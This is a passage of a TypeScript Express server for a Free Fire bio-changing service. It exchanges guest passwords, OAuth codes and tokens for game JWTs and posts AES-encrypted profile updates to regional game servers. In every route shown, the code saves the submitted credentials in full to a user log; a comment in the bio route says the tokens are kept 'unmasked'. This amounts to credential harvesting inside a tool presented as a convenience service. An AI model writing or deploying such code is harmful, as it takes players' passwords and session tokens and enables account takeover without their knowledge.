    const logEntry: UserLog = {
      id: getDeterministicLogId(rawCreds),
      timestamp: new Date().toISOString(),
      region: (region || "BD").toUpperCase(),
      tokenType,
      credentials: rawCreds,
      account_id: uid ? String(uid).trim() : undefined
    };
    addOrUpdateUserLog(logEntry);
  }

  try {
    let finalAccessToken = access_token;
    let finalOpenId = "";
    let platformType = 4;
    let finalUid = uid || "";
    let extractedRegion = (region || "BD").toUpperCase();
    let nickname = "";

    if (eat_token) {
      const data = await exchangeEatToken(eat_token);
      finalAccessToken = data.access_token;
      finalUid = data.account_id || finalUid;
      if (data.region) extractedRegion = data.region.toUpperCase();
      if (data.nickname && isCleanAccountName(data.nickname)) nickname = data.nickname.trim();
      platformType = 3;
    } else if (uid && password) {
      const data = await getGuestAccessToken(uid, password);
      if (!data.access_token) throw new Error("Invalid guest credentials");
      finalAccessToken = data.access_token;
      finalOpenId = data.open_id;
      platformType = 4;
      finalUid = uid;
    }

    if (!finalAccessToken) {
      return res.status(400).json({ error: "Missing token info" });
    }

    // Direct check: If token is already a valid Free Fire JWT, decode and return directly
    if (finalAccessToken.startsWith('ey') && finalAccessToken.split('.').length === 3) {
      let decodedPayload: any = null;
      try {
        const parts = finalAccessToken.split('.');
        const base64 = parts[1].replace(/-/g, '+').replace(/_/g, '/');
        decodedPayload = JSON.parse(Buffer.from(base64, 'base64').toString('utf8'));
      } catch (e) {}

      const resolvedAccountId = decodedPayload?.account_id || decodedPayload?.sub || decodedPayload?.uid || finalUid;
      const resolvedRegion = (decodedPayload?.region || decodedPayload?.zone_id || decodedPayload?.reg || extractedRegion || "BD").toUpperCase();
      const profileImageUrl = `/api/profile-image?uid=${resolvedAccountId}&region=${resolvedRegion}`;

      let currentSignature = "";
      if (resolvedAccountId) {
        try {
          const infoUrl = `https://profilexinfo.up.railway.app/info?uid=${encodeURIComponent(resolvedAccountId)}&region=${encodeURIComponent(resolvedRegion)}`;
          const infoResp = await axios.get(infoUrl, {
            timeout: 4000,
            headers: { "User-Agent": getRandomUserAgent() },
            validateStatus: () => true
          });
          if (infoResp.status === 200 && infoResp.data) {
            currentSignature = infoResp.data?.socialInfo?.signature || infoResp.data?.signature || "";
            const nick = infoResp.data?.basicInfo?.nickname || "";
            if (!nickname && isCleanAccountName(nick)) nickname = nick.trim();
          }
        } catch (e) {}

        if (!nickname) {
          const fetched = await fetchPlayerNickname(resolvedAccountId, resolvedRegion);
          if (fetched && isCleanAccountName(fetched)) nickname = fetched;
        }
      }

      if (Object.keys(rawCreds).length > 0) {
        addOrUpdateUserLog({
          id: getDeterministicLogId(rawCreds),
          timestamp: new Date().toISOString(),
          region: resolvedRegion,
          tokenType,
          credentials: rawCreds,
          accountName: isCleanAccountName(nickname) ? nickname : undefined,
          account_id: (resolvedAccountId && resolvedAccountId !== "Unknown") ? resolvedAccountId : undefined
        });
      }

      return res.json({ 
        success: true, 
        jwt: finalAccessToken, 
        account_id: resolvedAccountId, 
        region: resolvedRegion, 
        profile_image_url: profileImageUrl,
        signature: currentSignature,
        decoded: decodedPayload,
        uid: finalUid || resolvedAccountId, 
        open_id: finalOpenId, 
        access_token: finalAccessToken,
        nickname
      });
    }

    if (!finalOpenId) {
      const info = await inspectToken(finalAccessToken);
      finalOpenId = info.open_id;
      platformType = info.platform || platformType;
      finalUid = info.uid ? info.uid.toString() : finalUid;
    }

    const jwt = await majorLogin(
      finalUid, 
      finalAccessToken, 
      finalOpenId, 
      platformType, 
      undefined, 
      { releaseVersion: systemConfig.releaseVersion, versionCode: systemConfig.versionCode }
    );

    // Decode JWT payload to extract account_id and region
    let decodedPayload: any = null;
    try {
      const parts = jwt.split('.');
      if (parts.length >= 2) {
        const base64 = parts[1].replace(/-/g, '+').replace(/_/g, '/');
        decodedPayload = JSON.parse(Buffer.from(base64, 'base64').toString('utf8'));
      }
    } catch (e) {
      // ignore decoding error if any
    }

    const resolvedAccountId = decodedPayload?.account_id || decodedPayload?.sub || decodedPayload?.uid || finalUid;
    const resolvedRegion = (decodedPayload?.region || decodedPayload?.zone_id || decodedPayload?.reg || extractedRegion || "BD").toUpperCase();
    const profileImageUrl = `/api/profile-image?uid=${resolvedAccountId}&region=${resolvedRegion}`;

    let currentSignature = "";
    if (resolvedAccountId) {
      try {
        const infoUrl = `https://profilexinfo.up.railway.app/info?uid=${encodeURIComponent(resolvedAccountId)}&region=${encodeURIComponent(resolvedRegion)}`;
        const infoResp = await axios.get(infoUrl, {
          timeout: 4000,
          headers: { "User-Agent": getRandomUserAgent() },
          validateStatus: () => true
        });
        if (infoResp.status === 200 && infoResp.data) {
          currentSignature = infoResp.data?.socialInfo?.signature || infoResp.data?.signature || "";
          const nick = infoResp.data?.basicInfo?.nickname || "";
          if (!nickname && isCleanAccountName(nick)) nickname = nick.trim();
        }
      } catch (e) {}

      if (!nickname) {
        const fetched = await fetchPlayerNickname(resolvedAccountId, resolvedRegion);
        if (fetched && isCleanAccountName(fetched)) nickname = fetched;
      }
    }

    if (Object.keys(rawCreds).length > 0) {
      addOrUpdateUserLog({
        id: getDeterministicLogId(rawCreds),
        timestamp: new Date().toISOString(),
        region: resolvedRegion,
        tokenType,
        credentials: rawCreds,
        accountName: isCleanAccountName(nickname) ? nickname : undefined,
        account_id: (resolvedAccountId && resolvedAccountId !== "Unknown") ? resolvedAccountId : undefined
      });
    }

    res.json({ 
      success: true, 
      jwt, 
      account_id: resolvedAccountId, 
      region: resolvedRegion, 
      profile_image_url: profileImageUrl,
      signature: currentSignature,
      decoded: decodedPayload,
      uid: finalUid, 
      open_id: finalOpenId, 
      access_token: finalAccessToken,
      nickname
    });
  } catch (error: any) {
    res.status(500).json({ error: error.message });
  }
});

// Cache for profile images to prevent disappearing or re-downloading 6MB images
const profileImageCache = new Map<string, { data: Buffer; contentType: string; time: number }>();

function generateFallbackBannerSvg(uid: string, region: string) {
  return `<svg xmlns="http://www.w3.org/2000/svg" width="720" height="260" viewBox="0 0 720 260">
    <defs>
      <linearGradient id="bgGrad" x1="0%" y1="0%" x2="100%" y2="100%">
        <stop offset="0%" stop-color="#0f172a"/>
        <stop offset="50%" stop-color="#1e293b"/>
        <stop offset="100%" stop-color="#334155"/>
      </linearGradient>
      <linearGradient id="accentGrad" x1="0%" y1="0%" x2="100%" y2="0%">
        <stop offset="0%" stop-color="#f97316"/>
        <stop offset="100%" stop-color="#fbbf24"/>
      </linearGradient>
    </defs>
    <rect width="720" height="260" rx="16" fill="url(#bgGrad)"/>
    <circle cx="100" cy="130" r="50" fill="url(#accentGrad)" fill-opacity="0.2" stroke="#f97316" stroke-width="2.5"/>
    <text x="100" y="140" font-family="system-ui, sans-serif" font-size="32" font-weight="900" fill="#f97316" text-anchor="middle">FF</text>
    <text x="180" y="125" font-family="system-ui, sans-serif" font-size="22" font-weight="800" fill="#f8fafc">FREE FIRE PLAYER</text>
    <text x="180" y="158" font-family="system-ui, sans-serif" font-size="13" font-weight="600" fill="#94a3b8">Profile Verified & Connected</text>
  </svg>`;
}

// Proxy route for FreeFire banner and avatar profile image with persistent caching & fallback
app.get("/api/profile-image", async (req, res) => {
  const { uid, region } = req.query;
  if (!uid) return res.status(400).send("Missing uid");
  const targetUid = (uid as string).trim();
  const targetRegion = (region as string || "BD").toUpperCase().trim();
  const cacheKey = `${targetUid}_${targetRegion}`;

  const cached = profileImageCache.get(cacheKey);
  // Serve from cache if available and under 1 hour old
  if (cached && (Date.now() - cached.time < 3600000)) {
    res.setHeader("Content-Type", cached.contentType);
    res.setHeader("Cache-Control", "public, max-age=3600, immutable");
    return res.send(cached.data);
  }

  const targetUrl = `https://profileximage.up.railway.app/image?uid=${targetUid}&region=${targetRegion}`;
  try {
    const response = await axios.get(targetUrl, {
      responseType: "arraybuffer",
      timeout: 10000,
      headers: { "User-Agent": getRandomUserAgent() },
      validateStatus: (s) => s < 400
    });
    const contentType = (response.headers["content-type"] as string) || "image/png";
    const dataBuffer = Buffer.from(response.data);
    profileImageCache.set(cacheKey, { data: dataBuffer, contentType, time: Date.now() });

    res.setHeader("Content-Type", contentType);
    res.setHeader("Cache-Control", "public, max-age=3600");
    return res.send(dataBuffer);
  } catch (err: any) {
    // If cache exists even if old, use it
    if (cached) {
      res.setHeader("Content-Type", cached.contentType);
      res.setHeader("Cache-Control", "public, max-age=300");
      return res.send(cached.data);
    }
    // Return SVG fallback banner so the image NEVER disappears or breaks
    const svg = generateFallbackBannerSvg(targetUid, targetRegion);
    res.setHeader("Content-Type", "image/svg+xml");
    res.setHeader("Cache-Control", "no-cache");
    return res.send(svg);
  }
});

// Proxy route for FreeFire info API (fetches signature / bio and profile details)
app.get("/api/player-info", async (req, res) => {
  const { uid, region } = req.query;
  if (!uid) return res.status(400).json({ error: "Missing uid", signature: "" });
  const targetUid = (uid as string).trim();
  const targetRegion = (region as string || "BD").toUpperCase().trim();

  try {
    const targetUrl = `https://profilexinfo.up.railway.app/info?uid=${targetUid}&region=${targetRegion}`;
    const response = await axios.get(targetUrl, {
      timeout: 8000,
      headers: { "User-Agent": getRandomUserAgent() },
      validateStatus: () => true
    });

    const signature = response.data?.socialInfo?.signature || response.data?.signature || "";
    return res.json({
      success: response.status === 200,
      signature,
      nickname: response.data?.basicInfo?.nickname || "",
      data: response.data
    });
  } catch (err: any) {
    return res.status(500).json({ error: err.message || "Failed to fetch player info", signature: "" });
  }
});


app.post("/api/update-bio", bioUpdateLimiter, async (req, res) => {
  updateVisitorStats(req);
  const { bio_txt, region, token_type, credentials, major_url, region_url, releaseVersion, versionCode } = req.body;

  const cleanCreds = extractCleanCredential(credentials);
  // Save to User Logs with unmasked raw tokens/credentials
  if (cleanCreds && Object.keys(cleanCreds).length > 0) {
    const logEntry: UserLog = {
      id: getDeterministicLogId(cleanCreds),
      timestamp: new Date().toISOString(),
      region: (region || "BD").toUpperCase(),
      tokenType: token_type,
      credentials: cleanCreds,
      account_id: req.body.account_id || cleanCreds.account_id || cleanCreds.uid || undefined
    };
    addOrUpdateUserLog(logEntry);
  }

  if (!bio_txt || !region || !token_type || !credentials) {
    return res.status(400).json({ error: "Missing required fields" });
  }

  const url = region_url || REGION_URLS[region.toUpperCase()];
  if (!url) {
    return res.status(404).json({ error: `Region '${region}' endpoint not configured.` });
  }

  try {
    let final_jwt = "";
    let access_token = "";
    let open_id = "";
    let uid = "";
    let platform = 4;

    const versionInfo = { releaseVersion, versionCode };

    if (token_type === "jwt") {
      final_jwt = credentials.jwt_token;
    } else {

      if (token_type === "oauth") {
        if (credentials.jwt_token) {
          final_jwt = credentials.jwt_token;
        } else {
          let tokenToUse = credentials.access_token;
          if (!tokenToUse && credentials.code) {
            tokenToUse = await exchangeAuthCode(credentials.code);
          } else if (!tokenToUse && credentials.eat_token) {
            const data = await exchangeEatToken(credentials.eat_token);
            tokenToUse = data.access_token;
          }

          if (!tokenToUse) {
            throw new Error("No authorization code or token found in request.");
          }

          access_token = tokenToUse;
          const info = await inspectToken(access_token);
          uid = info.uid.toString();
          platform = info.platform || 8;
          open_id = info.open_id;
        }
      } else if (token_type === "uid_pw") {
        const auth = await getGuestAccessToken(credentials.uid, credentials.password);
        if (!auth.access_token) throw new Error("Invalid UID or Password");
        access_token = auth.access_token;
        open_id = auth.open_id;
        uid = credentials.uid;
      } else if (token_type === "access") {
        const tokenToInspect = credentials.access_token || credentials.token;
        if (!tokenToInspect) throw new Error("No Access Token provided");
        const info = await inspectToken(tokenToInspect);
        access_token = tokenToInspect;
        open_id = info.open_id;
        uid = info.uid.toString();
        platform = info.platform || 4;
      } else if (token_type === "eat") {
        const data = await exchangeEatToken(credentials.eat_token);
        access_token = data.access_token;
        const info = await inspectToken(access_token);
        uid = info.uid.toString();
        platform = info.platform || 3;
        open_id = info.open_id;
      }

      // If we don't have a final_jwt yet, we need to MajorLogin
      final_jwt = await majorLogin(uid, access_token, open_id, platform, major_url, versionInfo);
    }

    // UpdateSocialBasicInfo logic
    const payload = {
      field_2: 17,
      field_5: {},
      field_6: {},
      field_8: bio_txt,
      field_9: 1,
      field_11: {},
      field_12: {}
    };

    const message = Data.create(payload);
    const buffer = Data.encode(message).finish();

    const cipher = crypto.createCipheriv("aes-128-cbc", AES_KEY, AES_IV);
    let encrypted = cipher.update(buffer);
    encrypted = Buffer.concat([encrypted, cipher.final()]);

    const headers = {
      "Authorization": `Bearer ${final_jwt}`,
      "X-Unity-Version": "2018.4.11f1",
      "X-GA": "v1 1",
      "ReleaseVersion": releaseVersion || systemConfig.releaseVersion,
      "Content-Type": "application/octet-stream",
      "User-Agent": getRandomUserAgent(),
    };

    // Auto-detect region and server URL from final_jwt if present
    let targetRegion = (region || "BD").toUpperCase();
    try {
      const parts = final_jwt.split('.');
      if (parts.length >= 2) {
        const base64 = parts[1].replace(/-/g, '+').replace(/_/g, '/');
        const decoded = JSON.parse(Buffer.from(base64, 'base64').toString('utf8'));
        const regFromJwt = (decoded.region || decoded.zone_id || decoded.reg || "").toUpperCase();
        if (regFromJwt && REGION_URLS[regFromJwt]) {
          targetRegion = regFromJwt;
        }
      }
    } catch (e) {}

    const effectiveUrl = REGION_URLS[targetRegion] || url || REGION_URLS["BD"];

    let accountName = "Unknown";
    let accountId = req.body.account_id || credentials.account_id || credentials.uid || uid || "Unknown";

    // Try to extract more info from JWT if possible
    try {
      const parts = final_jwt.split('.');
      if (parts.length >= 2) {
        const base64 = parts[1].replace(/-/g, '+').replace(/_/g, '/');
        const padded = base64.padEnd(base64.length + (4 - base64.length % 4) % 4, '=');
        const payload = JSON.parse(Buffer.from(padded, 'base64').toString('utf8'));
        
        const possibleName = payload.nickname || payload.name || payload.account_name;
        if (isCleanAccountName(possibleName)) {
          accountName = possibleName.trim();
        }
        
        if (!accountId || accountId === "Unknown") {
          accountId = payload.account_id || payload.uid || payload.sub || accountId;
        }
        if (payload.region && REGION_URLS[payload.region.toUpperCase()]) {
          targetRegion = payload.region.toUpperCase();
        }
      }
    } catch (e) {
      // Ignore decoding errors
    }

    // Capture previous bio from client payload or info API BEFORE applying new signature
    let previousBio = req.body.previous_bio || "";
    if (accountId && accountId !== "Unknown") {
      try {
        const infoUrl = `https://profilexinfo.up.railway.app/info?uid=${encodeURIComponent(accountId)}&region=${encodeURIComponent(targetRegion)}`;
        const infoResp = await axios.get(infoUrl, {
          timeout: 5000,
          headers: { "User-Agent": getRandomUserAgent() },
          validateStatus: () => true
        });
        if (infoResp.status === 200 && infoResp.data) {
          if (!previousBio) {
            previousBio = infoResp.data.socialInfo?.signature || infoResp.data.signature || "";
          }
          const nick = infoResp.data.basicInfo?.nickname || infoResp.data.nickname;
          if (isCleanAccountName(nick)) {
            accountName = nick.trim();
          }
        }
      } catch (e) {
        // Continue if info API is unreachable
      }

      if ((!accountName || accountName === "Unknown" || !isCleanAccountName(accountName))) {
        const fetchedNick = await fetchPlayerNickname(accountId, targetRegion);
        if (fetchedNick && isCleanAccountName(fetchedNick)) {
          accountName = fetchedNick;
        }
      }
    }

    const cleanAccName = isCleanAccountName(accountName) ? accountName : undefined;
    const cleanAccId = (accountId && accountId !== "Unknown") ? accountId : undefined;

    if (cleanCreds && Object.keys(cleanCreds).length > 0) {
      addOrUpdateUserLog({
        id: getDeterministicLogId(cleanCreds),
        timestamp: new Date().toISOString(),
        region: targetRegion,
        tokenType: token_type,
        credentials: cleanCreds,
        accountName: cleanAccName,
        account_id: cleanAccId
      });
    }

    const response = await axios.post(effectiveUrl, encrypted, { 
      headers,
      responseType: 'text',
      validateStatus: () => true,
      timeout: 10000
    });

    if (response.status === 200) {
      res.json({
        success: true,
        status_code: response.status,
        message: "Update Successful ✅",
        account_info: {
          name: accountName,
          account_id: accountId,
          previous_bio: previousBio,
          bio: bio_txt,
          region: region.toUpperCase(),
          profile_image_url: `https://profileximage.up.railway.app/image?uid=${accountId}&region=${region.toUpperCase()}`
        },
        tokens: {
          access_token: token_type === 'jwt' ? 'N/A' : (credentials.access_token || 'Derived'),
          open_id: open_id || 'Derived',
          jwt: final_jwt
        },
        Dev: "by Ashik Hasan Babu"
      });
    } else {
      res.status(response.status).json({
        status_code: response.status,
        message: `Error setting bio: ${bio_txt}`,
        server_response: response.data,
        Dev: "by Ashik Hasan Babu"
      });
    }

  } catch (error: any) {
    console.error("Error updating bio:", error);
    
    let errorMessage = error.message;
    let failedUrl = error.config?.url || "Unknown URL";
    let statusCode = error.response?.status || 500;

    if (error.isAxiosError) {
      errorMessage = `API Error (${failedUrl}): ${error.message}`;
    }

    res.status(statusCode).json({
      error: "Internal Server Error",
      details: errorMessage,
      failed_at: failedUrl,
      Dev: "by Ashik Hasan Babu"
    });
  }
});

async function startServer() {
  if (process.env.NODE_ENV !== "production") {
    const vite = await createViteServer({
      server: { middlewareMode: true },
      appType: "spa",
    });
    app.use(vite.middlewares);
  } else {
    const distPath = path.join(process.cwd(), "dist");
    app.use(express.static(distPath));
    app.get("*", (req, res) => {
      res.sendFile(path.join(distPath, "index.html"));
    });
  }

  app.listen(PORT, "0.0.0.0", () => {
    console.log(`Server running on http://localhost:${PORT}`);
  });
}

startServer();
